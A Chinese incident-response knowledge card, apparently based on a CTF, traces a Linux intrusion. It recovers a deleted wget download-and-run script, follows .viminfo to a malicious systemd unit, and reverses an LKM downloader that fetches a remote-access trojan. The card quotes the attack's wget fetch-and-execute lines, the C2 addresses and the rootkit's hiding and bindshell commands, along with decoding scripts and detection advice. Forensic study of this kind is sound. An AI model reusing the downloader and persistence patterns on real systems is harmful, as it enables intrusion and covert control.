---
id: defense-incident-response-linux-viminfo-systemd-lkm-downloader-pivot
title: Linux 应急溯源链：.raw 镜像恢复删除下载脚本 + .viminfo 定位被编辑的 systemd 服务，顺链找到 LKM 下载者与远控木马
type: scenario
domain: defense
path: defense/incident-response
technique: linux-viminfo-systemd-lkm-downloader-artifact-pivot
tags:
- incident-response
- forensics
- linux
- lkm
- rootkit
- systemd
- viminfo
- disk-image
- deleted-file-recovery
- malware-triage
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-09'
updated: '2026-12-09'
verification:
  verified_by: verifier-V1013
  verified_at: '2026-12-09T22:58:14+08:00'
  notes: 已对照原文并逐张核对26张截图：1.txt 内容（wget -quiet http://mirror.unknownrepo.net/f/l/a/g/system_upgrade -O /tmp/.system_upgrade + chmod/执行）、.viminfo 路径、system-upgrade.service 的 insmod 内核模块路径、download_and_execute 的 wget 参数与 chmod/run、qword 0x30303B7471757569 小端+strcpy 拼接后逐字节-1 还原 URL、unk_4beffd 23 字节 ^0x69 得 ThIS_1S_th3_S3cR3t_fl@g 均与原文一致；rootkit 命令表与题目6/7未复现已以边界注明；无CVE/版本需标注。
url: /docs/defense/incident-response/defense-incident-response-linux-viminfo-systemd-lkm-downloader-pivot/
draft: false
kb_aliases:
- system-upgrade.ko
- .viminfo 取证
- systemd 服务加载内核模块
- LKM 下载者
- systemd-agentd
- 删除文件恢复找木马
- 192.168.57.203:4948
---

## 一句话结论

面对一台只剩 `.raw` 磁盘镜像、入侵脚本已删除的 Linux 主机，可按“文件系统痕迹串联”溯源：镜像挂载后用删除文件恢复找回曾执行的下载命令（如 `wget ... -O /tmp/.system_upgrade`），再读取用户家目录的 `.viminfo`（Vim 会记录最近编辑文件路径）定位到被编辑过的 `/etc/systemd/system/system-upgrade.service`；该服务在多用户模式下加载自定义内核模块 `system-upgrade.ko`，模块内的 `download_and_execute` 用 `call_usermodehelper` 调 `wget` 循环下载远控木马 `systemd-agentd` 并 `-c <C2 IP>` 启动，最终得到木马下载 URL、C2 `192.168.57.203:4948` 与木马通信 XOR 密钥。

## 原理

- **删除文件恢复**：ext4 等文件系统删除文件后 inode/数据块在未被覆盖前仍可恢复（R-Studio/TestDisk/FTK 等）。本题恢复出的 `1.txt` 保留了 `wget http://mirror.unknownrepo.net/f/l/a/g/system_upgrade -O /tmp/.system_upgrade` 与 chmod 命令，说明“更新脚本”实际是外部下载并执行，暴露原始落地名 `.system_upgrade`。
- **`.viminfo` 是编辑痕迹**：Vim 在用户家目录维护 `.viminfo`，记录最近编辑/打开文件的路径与光标位置。恶意脚本或入侵者若用 vim 编辑过 `system-upgrade.service`，该路径会留在 `.viminfo` 中，成为从“用户目录”跳到“系统服务目录”的关键线索。
- **systemd 服务作为持久化载体**：`/etc/systemd/system/system-upgrade.service` 在 `multi-user.target` 后执行加载自定义内核模块 `system-upgrade.ko` 的单元；服务名与模块名刻意使用“系统升级”语义伪装（system-upgrade / system_upgrade），降低运维警觉。
- **LKM 下载者的自恢复链**：`system-upgrade.ko` 的 `download_and_execute` 先判断 `/lib/systemd/systemd-agentd` 是否存在——存在则 `chmod +x` 后运行 `/lib/systemd/systemd-agentd -c 192.168.57.203`；不存在则 `call_usermodehelper("/usr/bin/wget", ["wget","-O","/tmp/systemd-agentd","--no-check-certificate","https://192.168.57.207/.../agent"])` 循环下载，检查 `/tmp/systemd-agentd` 非空后 chmod 并运行。这样即使木马被删，模块仍能重新拉取，形成自愈。
- **URL 混淆与还原**：URL 由两段拼成——`*(_QWORD *)v2 = 0x30303B7471757569`（小端存储为 `iuuqt;00`）加 `strcpy` 拷贝的剩余字节，组成 55 字节串后逐字节 `-1`（偏移量 1 的凯撒位移），还原为 `https://192.168.57.207/wp-content/uploads/2025/02/agent`。整数赋值按小端、strcpy 按正序，二者拼接顺序是还原关键。
- **rootkit 隐藏能力**：模块（原文经 AI 辅助分析）注册 `HIDEME/SHOWME`、`HIDE_DENT/SHOW_HIDDEN_DENT`、`HIDE_TCP/UDP_PORT/IP`、`BINDSHELL_CREATE`、`RUN_CUSTOM_BASH` 等命令，默认隐藏 `systemd-agentd`、`system-upgrade`、`system_upgrade` 名称及端口 `4948/1337/8080`、IP `192.168.57.203/127.0.0.1`，具备内核级文件/网络/进程隐藏与后门操作能力。
- **木马通信密钥**：对远控木马 `systemd-agentd` 的 `unk_4beffd` 数据逐字节异或 `0x69` 可还原字符串 `ThIS_1S_th3_S3cR3t_fl@g`，即通信加密密钥。
- **为什么有效**：整套溯源不依赖内存或日志，只用磁盘上的“残留痕迹”：删除文件、编辑器缓存、服务单元、模块文件层层指向同一事件；攻击者清理了原始脚本却难以清理所有这些派生痕迹。

## 触发条件

- 具备主机磁盘镜像（`.raw` 等）或可离线挂载的取证环境，可用 FTK Imager/R-Studio/TestDisk 等工具。
- 入侵脚本已被删除但磁盘数据块未被覆盖；存在 Vim 编辑痕迹（`.viminfo`）。
- 主机使用 systemd，且存在加载自定义内核模块的可疑 unit；内核允许加载该模块（未开启模块签名/lockdown 时更易）。
- 分析侧可用 IDA 等逆向 `.ko` 文件。

## 利用步骤

（以下为取证分析步骤）

1. 用 FTK Imager 挂载/打开 `.raw` 镜像，或直接用 R-Studio 等按文件系统解析；对目标分区做扫描，恢复删除文件。
2. 在恢复结果中筛命令历史/脚本：找到 `1.txt` 一类记录，提取 `wget ... -O /tmp/.system_upgrade` 与 chmod 命令，记录原始下载地址与落地名。
3. 到用户家目录读取 `.viminfo`（`strings`/`grep` 路径关键字），找到最近编辑文件 `system-upgrade.service`，据此到 `/etc/systemd/system/` 定位 unit。
4. 查看 unit 内容（`ExecStart`/加载模块命令），确认 `system-upgrade.ko` 及其内核版本路径 `/lib/modules/5.4.0-84-generic/kernel/drivers/system/`。
5. 将 `.ko` 取出到分析机，IDA 打开后 `Shift+F12` 搜字符串：`wget`、IP、URL 片段、`chmod`、`run` 等，定位 `download_and_execute`。
6. 还原 URL：按“qword 小端 + strcpy 正序拼接 55 字节、逐字节 -1”写脚本解密（见 PoC），得到木马下载地址。
7. 按 `download_and_execute` 逻辑确认木马本体路径：`/lib/systemd/systemd-agentd`（本地已存在时直接 chmod+run；不存在则下载到 `/tmp/systemd-agentd` 后运行），命令行 `-c <C2 IP>` 给出 C2 IP，端口按 `4948/1337/8080` 逐个验证。
8. 逆向木马本体：定位密文数据 `unk_4beffd` 与异或循环，按单字节密钥（`0x69`）解出通信密钥。
9. 汇总 IOC：C2 `192.168.57.203:4948`、下载服务器 `192.168.57.207` 与 URL 路径、模块/服务/木马文件名与哈希、隐藏端口/IP 列表。

## PoC

URL 凯撒位移还原（按原文脚本整理，未在本机执行）：

```python
c = "iuuqt;002:3/279/68/3180xq.dpoufou0vqmpbet031360130bhfou"
for i in c:
    print(chr(ord(i) - 1), end="")
# https://192.168.57.207/wp-content/uploads/2025/02/agent
```

木马通信密钥异或还原（按原文脚本整理）：

```python
c = [0x3D, 1, 0x20, 0x3A, 0x36, 0x58, 0x3a, 0x36, 0x1d, 1, 0x5a, 0x36,
     0x3a, 0x5a, 0xa, 0x3b, 0x5a, 0x1d, 0x36, 0xf, 5, 0x29, 0xe]
print("".join(chr(i ^ 0x69) for i in c))
# ThIS_1S_th3_S3cR3t_fl@g
```

LKM 下载者关键逻辑（按原文反汇编整理）：

```c
// 文件存在则直接运行：chmod +x /lib/systemd/systemd-agentd
// 然后 /lib/systemd/systemd-agentd -c 192.168.57.203
// 不存在则循环：
call_usermodehelper("/usr/bin/wget",
    {"/usr/bin/wget", "-O", "/tmp/systemd-agentd", "--no-check-certificate",
     "https://192.168.57.207/wp-content/uploads/2025/02/agent"}, env, 2);
// 下载成功（文件非空）后 chmod +x /tmp/systemd-agentd 并运行
```

## 变体与关联

- 变体：原始脚本可能被安全删除/覆写，但下载记录还可能出现在 shell history、审计日志、systemd journal、包管理器缓存中；`.viminfo` 可换成 `.bash_history`、编辑器 swap 文件、`~/.local/share/recently-used.xbel` 等痕迹。
- 变体：模块可用 `modules-load.d`、initramfs、其他 service unit 加载；隐藏能力可扩展到 netfilter hook、syscall 表 hook 等（见关联卡）。
- 关联：`[[pentest-persistence-lkm-watchdog-bindshell-module-hiding]]`（LKM watchdog/bind shell/模块隐藏的攻击机制）；`[[defense-incident-response-lkm-diamorphine-modules-dep-secret-reveal]]`（LKM rootkit 的另一条应急揭示路径）；`[[defense-incident-response-hidden-dotfile-base64-decode]]`（隐藏点文件取证对照）；`[[defense-incident-response-linux-c2-watchdog-cleanup-order]]`（清理顺序）。
- 边界：原文为 CTF 复盘，题目 6/7（获取攻击者服务器权限）无远程环境未复现；rootkit 控制命令列表来自 AI 辅助解读混淆函数名，具体函数语义未逐条验证；`.viminfo` 与删除文件恢复的细节依赖镜像状态。

## 检测与防御

- 检测：`.viminfo`/`.bash_history` 等用户痕迹中出现 `/etc/systemd/system/`、`.ko`、`wget` 相关路径；systemd unit 中出现加载自定义 `.ko` 的命令或 `insmod`/`modprobe` 异常名；`/lib/modules/$(uname -r)/kernel/` 下出现非发行版自带模块与异常修改时间；`modules.dep` 被修改。
- 检测：内核模块隐藏的迹象（`lsmod` 缺失但 `/proc/kallsyms`/内存存在模块结构、端口监听无进程关联）；`wget` 从非业务地址下载文件到 `/tmp` 并由内核线程拉起。
- 防御：启用内核模块签名与 Secure Boot/lockdown（阻止加载未签名 .ko）；sha256 校验 `/lib/modules` 与关键 systemd unit；限制 /tmp 可执行与出网白名单；对 systemd unit 变更做完整性监控。
- 响应：离线取证优先（镜像+删除恢复+`.viminfo`），按 IOC 定位 C2 与下载服务器；清理时先处置 service unit 与模块加载持久化点，再删木马与模块（模块隐藏时参考关联卡的揭示/卸载方法），最后轮换主机凭据并评估横向。
